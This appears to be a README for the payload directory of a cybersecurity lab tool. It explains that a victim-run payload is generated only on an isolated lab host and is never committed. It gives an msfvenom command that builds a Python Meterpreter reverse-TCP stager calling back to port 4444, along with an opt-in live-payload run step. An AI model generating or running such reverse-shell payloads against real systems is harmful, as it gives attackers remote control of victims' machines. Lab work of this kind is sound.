# payload/ — generated on the live host, kept on the host

This directory holds the payload the victim runs. It is generated once, on the live-payload host,
and never committed (see .gitignore): a working payload is a weapon, and the whole point of
live-payload mode is that the payload bytes and the captures stay on the lab host
(references/safety.md, "Live-payload mode"; out/REMOTE-ONLY.txt lists the capture hashes).

Generate the stager with the Metasploit image from issue #59, before the run:

    msfvenom -p python/meterpreter/reverse_tcp LHOST=generator LPORT=4444 -f raw -o payload/stager.py

Then run the lab (opt-in):

    cyberlab run <lab> session --live-payload

The operator (multi/handler) is scripted in ../operator.rc and ../operator_session.rc.
